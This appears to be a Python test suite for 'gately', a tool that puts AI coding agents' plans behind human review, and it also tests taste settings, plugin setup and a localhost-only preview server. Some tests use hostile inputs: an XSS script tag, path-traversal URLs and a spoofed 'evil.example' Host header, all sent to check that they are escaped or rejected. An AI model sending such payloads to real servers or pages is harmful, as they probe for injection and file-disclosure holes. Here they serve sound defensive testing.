        "Acceptance criteria": "- AC1: `add(2, 3)` returns 5\n- AC2: nothing else changes"}
    APPROACH = ("Each finding gets the **smallest** fix.\n\n- **Add (AC1).** `app.py` returns the sum\n"
                "  - nested detail\n- <script>alert(1)</script> is shown as text")

    def at_gate(self, requirement=None):
        run = self.engine.start("standard", "Fix add so two plus three is five, and keep every other function as it is")
        self.fill(run, "requirement", report(["Goal", "Scope", "Out of scope", "Acceptance criteria", "States and transitions",
                                              "Open questions"], {**self.REQUIREMENT, **(requirement or {})}))
        self.engine.submit(run.id)
        self.fill(run, "design", report(["Approach", "Files to change", "Risks", "Rollback", "How it will be checked"],
                                        {"Approach": self.APPROACH}))
        self.plan(run, checks=[{"id": "app", "argv": [sys.executable, "-B", "check_app.py"], "required": True, "criteria": ["AC1"]},
                               {"id": "note", "argv": ["grep", "-q", "two plus three", "app.py"], "required": True,
                                "criteria": ["AC2"]}], allowed=("app.py", "docs/**"))
        self.engine.submit(run.id)
        return run

    def test_the_page_says_what_it_proposes_and_what_will_run(self):
        run = self.at_gate()
        page = Path(self.engine.review(run.id)).read_text(encoding="utf-8")
        self.assertIn("<title>gately: Close the small findings left by the last review</title>", page)
        self.assertIn("<h1>Close the small findings left by the last review</h1>", page)
        self.assertIn("Fix add so two plus three is five, and keep every other function as it is", page, "the full request")
        glance = page[page.index("At a glance"):page.index("Full reports")]
        self.assertIn("\\u003ccode>add(2, 3)\\u003c/code> returns 5", page, "what it delivers, rendered, as a card")
        self.assertNotIn("returns 5", glance, "each item shows once: what you get is only a card in the panel")
        self.assertNotIn("check_app.py", glance, "each item shows once: the commands are only cards in the panel")
        self.assertNotIn("AC1", glance, "no numbered labels")
        self.assertIn("<code>app.py</code>", glance)
        self.assertIn("<code>docs/**</code>", glance)
        self.assertIn("grep -q &#x27;two plus three&#x27; app.py", page, "the exact command, quoted as a shell would")
        self.assertIn("check_app.py", page)
        self.assertIn("gately will run this exact command on your Mac. ", page, "a plain line above the command")
        self.assertNotIn("text-transform", page, "labels are sentence case")
        self.assertIn("The footer&#x27;s contact links", glance, "what is out of scope")
        self.assertIn("Each finding gets the <strong>smallest</strong> fix.", glance, "the approach in a line")
        self.assertIn("Implement the approved plan", glance, "what approving does next")
        self.assertIn("<li>Write the delivery summary</li><li>Done</li>", glance)
        self.assertIn("<strong>Add (AC1).</strong> <code>app.py</code> returns the sum<ul><li>nested detail</li></ul>", page)
        self.assertNotIn("<script>alert", page)
        self.assertIn("&lt;script&gt;alert(1)&lt;/script&gt; is shown as text", page)
        self.assertNotIn("<pre style", page, "reports are rendered, not raw text")
        self.assertNotIn("is cut", page)

    def test_the_review_page_has_a_hint_for_beginners(self):
        hint = "press Change and say what you want instead"
        run = self.at_gate()
        self.assertNotIn(hint, Path(self.engine.review(run.id)).read_text(encoding="utf-8"))
        profile.save({"experience": "little"})
        self.assertIn(hint, Path(self.engine.review(run.id)).read_text(encoding="utf-8"))

    def test_the_notes_section_is_only_for_a_design(self):
        # The panel builds the notes section only when the page data carries its hint, and the data carries it only
        # for a design (checked in a real browser by hand: the section shows with a design and is absent without).
        run = self.at_gate()
        page = Path(self.engine.review(run.id)).read_text(encoding="utf-8")  # reports only: no design to pin notes on
        self.assertIn('"has_design": false', page)
        self.assertIn('"notes_hint": ""', page)
        self.assertNotIn("Option and click", page, "no Option-click note without a design")
        self.assertIn("if(S.notes_hint)html+=", page)
        self.assertIn("if(!S.has_design||!(commenting||e.altKey))return", page, "Option-click does nothing without one")
        data = review.prepare({"title": "x"}, has_design=True)
        self.assertEqual("Hold \u2325 Option and click", data["notes_hint"])
        self.assertEqual("", review.prepare({"title": "x"}, has_design=False)["notes_hint"])

    def test_a_command_is_new_unless_the_engine_says_it_was_approved(self):
        run = self.at_gate()
        page = Path(self.engine.review(run.id)).read_text(encoding="utf-8")
        self.assertIn("(it.tag==='a check you approved before'?'You approved it before.':'You have not approved it before.')",
                      page, "anything but the exact approved tag reads as not approved")
        self.assertIn('"a check you approved before" if "use" in c else "a new command"',
                      (ROOT / "gately" / "engine.py").read_text(encoding="utf-8"), "the tag the page switches on")
        glance = page[page.index("At a glance"):page.index("Full reports")]
        self.assertIn("Only these, and only after you approve this exact plan.", glance)

    def test_a_long_report_says_it_was_cut(self):
        run = self.at_gate({"Scope": "Every word counts here. " * 4000})
        page = Path(self.engine.review(run.id)).read_text(encoding="utf-8")
        self.assertIn("is cut", page)
        self.assertIn("01-requirement.md", page)

    def test_decisions_start_as_keep_and_count_notes_and_changes(self):
        run = self.at_gate()
        page = Path(self.engine.review(run.id)).read_text(encoding="utf-8")
        self.assertNotIn("decided", page, "no 'N of M decided'")
        self.assertIn("Everything starts as Keep", page)
        self.assertIn("words(t.notes,'note')+', '+words(t.changes,'change')", page, "the count reads N notes, M changes")
        review_ = {"gately_review": 1, "run": run.id, "step": "approve", "notes": [], "overall": "",
                   "items": [{"section": "criterion", "text": "AC1: add(2, 3) returns 5", "decision": "keep", "note": ""},
                             {"section": "criterion", "text": "AC2: nothing else changes", "decision": "keep",
                              "note": "and keep the docstring"},
                             {"section": "check", "text": "grep", "decision": "change", "note": "use a real test"}]}
        loaded = Run(self.engine.project, run.id)
        loaded.load()
        wanted = review.changes(review.parse(loaded, review_))
        self.assertEqual(["and keep the docstring", "use a real test"], [w["text"] for w in wanted],
                         "a kept item with a note is still passed on, as before")


class TasteSettings(Base):
    def test_no_settings_means_todays_default(self):
        self.assertEqual("default", taste.settings()["preset"])
        self.assertEqual("fail", taste.levels()["em dash"])
        self.assertEqual("warn", taste.levels()["AI look"])
        self.assertTrue(any("ghost" in v for v in taste.verdicts()))

    def test_presets_cover_every_rule_and_name_no_fixed_look(self):
        for name, preset in taste.presets().items():
            self.assertEqual(set(designlint.RULES), set(preset["rules"]), name)
            for line in preset["likes"] + preset["inspirations"]:
                self.assertNotRegex(line, r"#[0-9a-fA-F]{3,8}\b|\b(rgb|hsl)\(")
                self.assertNotRegex(line, r"(?i)\b(poppins|inter|georgia|iowan|helvetica|archivo|roboto)\b")
        self.assertEqual({"default", "plain"}, set(taste.presets()))

    def test_bad_settings_fall_back_part_by_part(self):
        taste.settings_path().write_text('{"preset": "x", "rules": {"em dash": "maybe", "emoji": "off", "nope": "fail"}, "verdicts": {}}', encoding="utf-8")
        s = taste.settings()
        self.assertEqual("default", s["preset"])
        self.assertEqual("fail", s["rules"]["em dash"])
        self.assertEqual("off", s["rules"]["emoji"])
        self.assertNotIn("nope", s["rules"])
        self.assertIsInstance(s["verdicts"], list)
        taste.settings_path().write_text("not json", encoding="utf-8")
        self.assertEqual("default", taste.settings()["preset"])

    def test_a_preset_given_as_a_list_or_object_falls_back(self):
        for bad in ('{"preset": ["plain"]}', '{"preset": {"x": 1}}', '{"preset": 3, "edited": "yes"}', "[1, 2]"):
            taste.settings_path().write_text(bad, encoding="utf-8")
            self.assertEqual("default", taste.settings()["preset"], bad)

    def test_rule_levels_reach_the_brief(self):
        brief = self.ui_brief()
        self.assertIn("em dash", brief.split("# Taste", 1)[1], "the default fails it, and the brief says so")
        taste.apply_preset("plain")
        taste.set_level("exclamation mark", "off")
        taste_part = self.ui_brief().split("# Taste", 1)[1]
        self.assertIn("Allowed by the owner's taste", taste_part)
        self.assertIn("exclamation mark", taste_part)
        craft = (ROOT / "gately" / "data" / "rules" / "craft.md").read_text(encoding="utf-8")
        self.assertNotIn("No em dashes", craft, "specific bans come from the taste, not the shared bar")

    def test_design_briefs_say_where_references_go(self):
        brief = self.ui_brief(to_direction=True)
        self.assertIn("references", brief)
        self.assertIn("Awwwards", brief)
        self.assertRegex(brief, r"artifacts[/\\]references")

    def test_design_briefs_use_unslop(self):
        brief = self.ui_brief(to_direction=True)
        self.assertIn("unslop", brief)
        self.assertIn("The owner's taste and this project's look win", brief.split("unslop", 1)[1])
        self.assertIn("spacing, colour, icons, copy, type, layout, details, visuals, motion", prompts.unslop_note("implement"))
        self.assertIn("finding", prompts.unslop_note("review"))
        self.assertIn("do not apply its fixes", prompts.unslop_note("review"))
        self.assertIn("[minor]", prompts.unslop_note("review"))
        self.assertEqual("", prompts.unslop_note("summary"))
        self.assertEqual("", prompts.unslop_note("requirement"))
        for step in ("direction", "design", "implement", "review"):
            self.assertIn("Do not stop to", prompts.unslop_note(step), step)

    def test_only_design_briefs_mention_unslop(self):
        run = self.engine.start("standard", "Fix the export script")
        self.fill(run, "requirement", report(["Goal", "Scope", "Out of scope", "Acceptance criteria", "States and transitions",
                                              "Open questions"], {"Acceptance criteria": "- AC1: add(2, 3) returns 5"}))
        self.engine.submit(run.id)
        briefs = {"design": prompts.build(self.engine, self.engine.status(run.id))}
        run = self.to_implement()
        briefs["implement"] = prompts.build(self.engine, self.engine.status(run.id))
        (self.repo / "app.py").write_text("def add(a, b):\n    return a + b\n", encoding="utf-8")
        self.fill(run, "implement", report(["What changed", "How I checked it", "Left out or unsure"]))
        self.engine.submit(run.id)
        briefs["review"] = prompts.build(self.engine, self.engine.status(run.id))
        for step, brief in briefs.items():
            self.assertIn(f"'{step}'", brief.splitlines()[0], "the brief is for that step")
            self.assertNotIn("unslop", brief, step)

    def test_apply_preset_and_change_one_rule(self):
        taste.apply_preset("plain")
        self.assertEqual("off", taste.levels()["em dash"])
        self.assertEqual([], taste.verdicts())
        self.assertFalse(taste.settings()["edited"])
        taste.set_level("em dash", "warn")
        self.assertEqual("warn", taste.levels()["em dash"])
        self.assertTrue(taste.settings()["edited"])
        with self.assertRaises(GatelyError):
            taste.set_level("em dash", "maybe")
        with self.assertRaises(GatelyError):
            taste.set_level("no such rule", "off")
        with self.assertRaises(GatelyError):
            taste.apply_preset("loud")

    def lint(self, name, text, **kw):
        (self.repo / name).write_text(text, encoding="utf-8")
        return [(f["level"], f["rule"]) for f in designlint.scan(self.repo, [name], **kw)]

    def test_default_levels_change_nothing(self):
        samples = {"a.html": "<p>Fast \u2014 and calm! \U0001F680 A seamless way</p><code>x</code>",
                   "b.css": "h1{font-family:Menlo;background-clip:text}", "c.css": "p{font-family:'Brand Sans'}"}
        for name, text in samples.items():
            self.assertEqual(self.lint(name, text), self.lint(name, text, levels=taste.levels()), name)

    def test_levels_turn_rules_down_or_off(self):
        taste.apply_preset("plain")
        found = self.lint("p.html", "<p>Great \u2014 done!</p>", levels=taste.levels())
        self.assertEqual([], [f for f in found if f[0] == "error"])
        taste.set_level("em dash", "warn")
        self.assertIn(("warning", "em dash"), self.lint("p.html", "<p>Great \u2014 done!</p>", levels=taste.levels()))
        taste.set_level("AI look", "fail")
        self.assertIn(("error", "AI look"), self.lint("g.css", "h1{background-clip:text}", levels=taste.levels()))

    def test_a_look_that_allows_monospace_still_wins(self):
        taste.set_level("monospace font", "fail")
        found = self.lint("m.css", "body{font-family:Menlo}", allow_mono=True, levels=taste.levels())
        self.assertNotIn(("error", "monospace font"), found)

    def ui_brief(self, repo=None, to_direction=False):
        engine = Engine(repo or self.repo, confirmer=self.person)
        run = engine.start("ui", "Make the timer page")
        if to_direction:
            r = Run(engine.project, run.id)
            r.load()
            (run.artifacts / r.state["steps"]["requirement"]["report"]).write_text(report(
                ["Goal", "Scope", "Out of scope", "Acceptance criteria", "States and transitions", "Open questions"],
                {"Acceptance criteria": "- AC1: the page shows a calm timer"}), encoding="utf-8")
            engine.submit(run.id)
        return prompts.build(engine, engine.status(run.id))

    def test_default_briefs_still_carry_the_default_verdicts(self):
        brief = self.ui_brief()
        self.assertIn("Reads as AI-made to the owner", brief)
        self.assertIn("ghost", brief)
        self.assertIn("This project's references and audience decide its look", brief)
        craft = (ROOT / "gately" / "data" / "rules" / "craft.md").read_text(encoding="utf-8")
        self.assertNotIn("the owner's own verdict", craft)
        self.assertNotIn("ghost", craft, "personal verdicts live in the default preset now")

    def test_two_projects_get_no_shared_font_or_colour_from_taste(self):
        for repo in (self.make_repo("bakery"), self.make_repo("planner")):
            taste_part = self.ui_brief(repo, to_direction=True).split("# Taste", 1)[1]
            self.assertNotRegex(taste_part, r"#[0-9a-fA-F]{3,8}\b")

    def test_plain_preset_has_no_verdicts_in_the_brief(self):
        taste.apply_preset("plain")
        self.assertNotIn("Reads as AI-made to the owner", self.ui_brief())

    def test_verdicts_can_be_added_and_removed(self):
        taste.add_verdict("  Big gradient   hero blobs ")
        self.assertIn("Big gradient hero blobs", taste.verdicts())
        count = len(taste.verdicts())
        taste.add_verdict("Big gradient hero blobs")
        self.assertEqual(count, len(taste.verdicts()), "no duplicates")
        taste.remove_verdict(taste.verdicts().index("Big gradient hero blobs"))
        self.assertNotIn("Big gradient hero blobs", taste.verdicts())
        with self.assertRaises(GatelyError):
            taste.remove_verdict(99)


class References(Base):
    def test_old_node_is_missing_node(self):
        old = lambda argv, **k: subprocess.CompletedProcess(argv, 0, stdout="v16.20.0\n")  # noqa: E731
        new = lambda argv, **k: subprocess.CompletedProcess(argv, 0, stdout="v20.11.1\n")  # noqa: E731
        self.assertFalse(references.node_ok(run=old, find=lambda n: "/x/" + n))
        self.assertTrue(references.node_ok(run=new, find=lambda n: "/x/" + n))
        self.assertFalse(references.node_ok(run=new, find=lambda n: None))

    def test_configured_reads_both_ais_settings_and_changes_nothing(self):
        claude = Path(self.tmp.name) / "claude.json"
        codex = Path(self.tmp.name) / "config.toml"
        claude.write_text('{"mcpServers": {"awwwards": {"command": "npx"}}}', encoding="utf-8")
        codex.write_text('[mcp_servers.other]\ncommand = "x"\n', encoding="utf-8")
        before = (claude.read_text(encoding="utf-8"), codex.read_text(encoding="utf-8"))
        self.assertEqual({"claude": True, "codex": False}, references.configured(claude, codex))
        codex.write_text('[mcp_servers.awwwards]\ncommand = "npx"\n', encoding="utf-8")
        self.assertEqual({"claude": True, "codex": True}, references.configured(claude, codex))
        self.assertEqual(before[0], claude.read_text(encoding="utf-8"))
        self.assertEqual({"claude": False, "codex": False},
                         references.configured(Path(self.tmp.name) / "none.json", Path(self.tmp.name) / "none.toml"))

    def test_node_installed_by_gately_is_on_the_mcp_path(self):
        self.assertIn("-e PATH=", references.setup_steps("claude", node=False))
        self.assertIn("node/bin", references.setup_steps("claude", node=False))
        self.assertIn("--env PATH=", references.setup_steps("codex", node=False))
        self.assertNotIn("PATH=", references.setup_steps("claude", node=True))

    def test_setup_asks_first_and_pins_the_version(self):
        text = references.setup_steps("claude", node=False)
        self.assertIn("Shall I add both?", text)
        only = references.setup_steps("claude", node=False, unslop=False)
        self.assertIn("Shall I add it?", only)
        self.assertIn("awwwards-mcp@1.23.0", only)
        self.assertIn("awwwards-mcp@1.23.0", text)
        self.assertIn("nodejs.org", text)
        self.assertIn("claude mcp add", text)
        self.assertIn("codex mcp add awwwards --env AWWWARDS_MCP_PROFILE=core", references.setup_steps("codex", node=True))
        self.assertNotIn("nodejs.org", references.setup_steps("codex", node=True))

    def test_unslop_added_reads_plugins_and_skill_folders(self):
        root = Path(self.tmp.name)
        plugins, skills, agents = root / "installed_plugins.json", root / "claude-skills", root / "agents-skills"
        none = references.unslop_added(plugins, skills, agents)
        self.assertEqual({"claude": False, "codex": False}, none)
        plugins.write_text('{"version": 2, "plugins": {"unslop@heydamir": [{}]}}', encoding="utf-8")
        (agents / "unslop").mkdir(parents=True)
        (agents / "unslop" / "SKILL.md").write_text("x", encoding="utf-8")
        before = plugins.read_text(encoding="utf-8")
        self.assertEqual({"claude": True, "codex": True}, references.unslop_added(plugins, skills, agents))
        self.assertEqual(before, plugins.read_text(encoding="utf-8"))
        plugins.unlink()
        (skills / "unslop").mkdir(parents=True)
        (skills / "unslop" / "SKILL.md").write_text("x", encoding="utf-8")
        self.assertTrue(references.unslop_added(plugins, skills, agents)["claude"], "a copied skill counts too")

    def test_unslop_added_counts_codex_skill_installer_folder(self):
        root = Path(self.tmp.name)
        codex_skills = root / "codex-home" / "skills"
        (codex_skills / "unslop").mkdir(parents=True)
        (codex_skills / "unslop" / "SKILL.md").write_text("x", encoding="utf-8")
        self.assertTrue(references.unslop_added(root / "none.json", root / "s", root / "a", codex_skills)["codex"])
        with mock.patch.dict(os.environ, {"CODEX_HOME": str(root / "codex-home")}):
            self.assertTrue(references.unslop_added(root / "none.json", root / "s", root / "a")["codex"])

    def test_unslop_check_survives_bad_plugin_files(self):
        root = Path(self.tmp.name)
        plugins = root / "installed_plugins.json"
        for bad in ("not json", '{"plugins": []}', "[1, 2]"):
            plugins.write_text(bad, encoding="utf-8")
            self.assertFalse(references.unslop_added(plugins, root / "s", root / "a")["claude"], bad)

    def test_unslop_steps_per_ai(self):
        claude = references.setup_steps("claude", node=True, awwwards=False)
        self.assertIn("claude plugin marketplace add heydamir/unslop", claude)
        self.assertIn("claude plugin install unslop@heydamir", claude)
        codex = references.setup_steps("codex", node=True, awwwards=False)
        self.assertIn("git clone --depth 1 https://github.com/heydamir/unslop", codex)
        self.assertIn("~/.agents/skills/", codex)
        self.assertIn("outside the sandbox", codex)
        for text in (claude, codex):
            self.assertIn("Damir Sokolovsky", text)
            self.assertNotIn("\u2014", text)

    def test_the_question_says_the_ai_changes_its_settings(self):
        for kw in ({}, {"awwwards": False}, {"unslop": False}):
            text = references.setup_steps("claude", True, **kw)
            self.assertIn("to my settings", text, kw)
            self.assertIn("from the internet", text, kw)
            self.assertEqual(1, text.count("free"), kw)

    def test_setup_asks_only_for_what_is_missing(self):
        text = references.setup_steps("claude", True, awwwards=False)
        self.assertIn("unslop", text)
        self.assertIn("Shall I add it?", text)
        self.assertNotIn("claude mcp add", text)
        self.assertNotIn("Awwwards", text)
        self.assertEqual("", references.setup_steps("claude", True, False, False))

    def test_briefs_tell_the_ai_to_save_and_credit_references(self):
        role = (ROOT / "gately" / "data" / "roles" / "art-director.md").read_text(encoding="utf-8")
        self.assertIn("references/", role)
        self.assertIn("references read, not seen", role)

    def test_review_page_shows_saved_references(self):
        run = self.at_gate()
        (run.artifacts / "references").mkdir()
        (run.artifacts / "references" / "calm-hero.png").write_bytes(PNG)
        page = Path(self.engine.review(run.id)).read_text(encoding="utf-8")
        self.assertIn("<h2>References</h2>", page)
        self.assertIn("calm hero", page)


class Taste(Base):
    def test_compare_flags_clashes_and_new_choices(self):
        taste.add("dislike", "glassy blur panels")
        taste.add("like", "one blue accent on navy")
        sorted_ = taste.compare(["Effect: glassy blur panels behind cards", "Colour: navy with one blue accent",
                                 "Layout: three columns of stats"])
        self.assertEqual(1, len(sorted_["clash"]))
        self.assertEqual(1, len(sorted_["liked"]))
        self.assertEqual(["Layout: three columns of stats"], [c for c, _ in sorted_["new"]])

    def test_proposals_wait_for_confirmation(self):
        taste.add("like", "warm off-white backgrounds", proposed=True)
        self.assertEqual([], taste.load()["Likes"])
        taste.confirm([1])
        self.assertEqual(1, len(taste.load()["Likes"]))


class NoNetwork(unittest.TestCase):
    OUTGOING = {"urllib", "ssl", "ftplib", "smtplib", "requests", "telnetlib", "xmlrpc", "asyncio", "imaplib", "poplib"}
    SERVER = {"http", "socketserver", "socket"}

    def test_no_outgoing_network_and_one_local_server(self):
        for path in (ROOT / "gately").glob("*.py"):
            tree = ast.parse(path.read_text(encoding="utf-8"), str(path))
            for node in ast.walk(tree):
                names = []
                if isinstance(node, ast.Import):
                    names = [a.name for a in node.names]
                elif isinstance(node, ast.ImportFrom) and node.module and node.level == 0:
                    names = [node.module]
                for name in names:
                    top = name.split(".")[0]
                    self.assertNotIn(top, self.OUTGOING, f"{path.name} imports {name}")
                    if top in self.SERVER:
                        # app.py only calls the desktop app on 127.0.0.1 (it runs no server and never goes outside)
                        self.assertIn(path.name, ("live.py", "app.py"), f"only live.py may run a server ({path.name} imports {name})")
        app_source = (ROOT / "gately" / "app.py").read_text(encoding="utf-8")
        self.assertIn('HTTPConnection("127.0.0.1"', app_source)
        source = (ROOT / "gately" / "live.py").read_text(encoding="utf-8")
        self.assertIn('HOST = "127.0.0.1"', source)
        self.assertNotIn("0.0.0.0", source)


class Live(Base):
    def setUp(self):
        super().setUp()
        import http.client
        self.http = http.client
        self.run_ = self.engine.start("standard", "Fix add so two plus three is five")
        (self.run_.artifacts / "mockup.html").write_text("<!doctype html><html><body><h1>Mockup</h1><button>Start</button></body></html>", encoding="utf-8")
        _, self.link = self.engine.live_start(self.run_.id)
        self.addCleanup(lambda: self.engine.live_stop(self.run_.id))
        from gately import live as live_mod
        self.live = live_mod
        self.data = live_mod.info(self.run_.dir)

    def test_local_only_and_guarded(self):
        self.assertTrue(self.link.startswith("http://127.0.0.1:"))
        self.assertEqual(200, self.request("GET", "")[0])
        self.assertEqual(404, self.request("GET", "", token="wrong-token")[0])
        self.assertEqual(404, self.request("GET", "", host=f"evil.example:{self.data['port']}")[0])
        self.assertEqual(404, self.request("GET", "files/../state.json")[0])
        self.assertEqual(404, self.request("GET", "files/%2e%2e/state.json")[0])
        status, headers, body = self.request("GET", "files/mockup.html")
        self.assertEqual(200, status)
        self.assertIn("default-src 'none'", headers["Content-Security-Policy"])
        self.assertNotIn("frame-src", headers["Content-Security-Policy"], "plain files cannot frame anything")
        (self.run_.artifacts / "review-approve.html").write_text("<!doctype html><iframe src='mockup.html'></iframe>", encoding="utf-8")
        status, headers, _ = self.request("GET", "files/review-approve.html")
        self.assertEqual(200, status)
        self.assertIn("frame-src 'self'", headers["Content-Security-Policy"], "the review page frames the designs")
        self.assertIn("connect-src 'self'", headers["Content-Security-Policy"], "the review page posts its decision")
        self.assertEqual(400, self.request("POST", "note", body=b'{"text":"hi"}', kind="text/plain")[0])
        self.assertEqual(400, self.request("POST", "note", body=json.dumps({"text": "x" * 70000}).encode())[0])
        self.assertEqual(404, self.request("POST", "approve", body=b"{}")[0], "the page cannot approve")

    def test_a_secret_that_starts_with_a_dash_still_starts_the_server(self):
        # token_urlsafe starts with "-" about 1 time in 64; argparse must not read it as an option
        run = self.engine.start("standard", "Another run for the dash test")
        dash = "-" + "x" * 31
        with mock.patch.object(self.live.secrets, "token_urlsafe", return_value=dash):
            data = self.live.start(run.dir)
        self.addCleanup(lambda: self.live.stop(run.dir))
        self.assertEqual(dash, data["token"])
        conn = self.http.HTTPConnection("127.0.0.1", data["port"], timeout=5)
        conn.request("GET", f"/t/{dash}/", headers={"Host": f"127.0.0.1:{data['port']}"})
        self.assertEqual(200, conn.getresponse().status)
        conn.close()

    def test_notes_variants_and_picks_flow(self):
        status, _, _ = self.request("POST", "note", body=json.dumps({"text": "Make Start bigger", "type": "dislike", "options": True,
                                                                         "fx": 0.5, "fy": 0.6, "element_text": "Start"}).encode())
        self.assertEqual(200, status)
        items = self.engine.live_wait(self.run_.id, timeout=3)
        self.assertEqual(1, len(items))
        self.assertIn("WANTS 3 OPTIONS", self.live.describe(items[0]))
        self.assertEqual([], self.engine.live_wait(self.run_.id, timeout=1), "each note is handed over once")
        state = json.loads(self.request("GET", "state")[2])
        self.assertEqual("seen", state["inbox"][0]["status"])
        folder = self.run_.artifacts / "live" / "round-1"
        folder.mkdir(parents=True)
        for k in "abc":
            (folder / f"{k}.html").write_text(f"<!doctype html><button>Start {k}</button>", encoding="utf-8")
        self.engine.live_publish(self.run_.id, 1, [("a", "Wider"), ("b", "Taller"), ("c", "Bolder")], "Three takes on Start")
        self.engine.live_say(self.run_.id, "", [items[0]["id"]])
        state = json.loads(self.request("GET", "state")[2])
        self.assertEqual(["a", "b", "c"], [v["key"] for v in state["rounds"][0]["variants"]])
        self.assertEqual("done", state["inbox"][0]["status"])
        self.assertEqual("Three takes on Start", state["messages"][0]["text"])
        self.assertEqual(200, self.request("POST", "pick", body=json.dumps({"round": 1, "key": "b", "text": "but rounder"}).encode())[0])
        picked = self.engine.live_wait(self.run_.id, timeout=3)
        self.assertIn("PICKED round 1 variant b: but rounder", self.live.describe(picked[0]))
        second = self.run_.artifacts / "live" / "round-2"
        second.mkdir(parents=True)
        (second / "d.html").write_text('<img src="https://example.com/x.png">', encoding="utf-8")
        (second / "a.html").write_text("<p>fine</p>", encoding="utf-8")
        with self.assertRaisesRegex(GatelyError, "internet"):
            self.engine.live_publish(self.run_.id, 2, [("d", "x"), ("a", "y")])


if __name__ == "__main__":
    unittest.main()
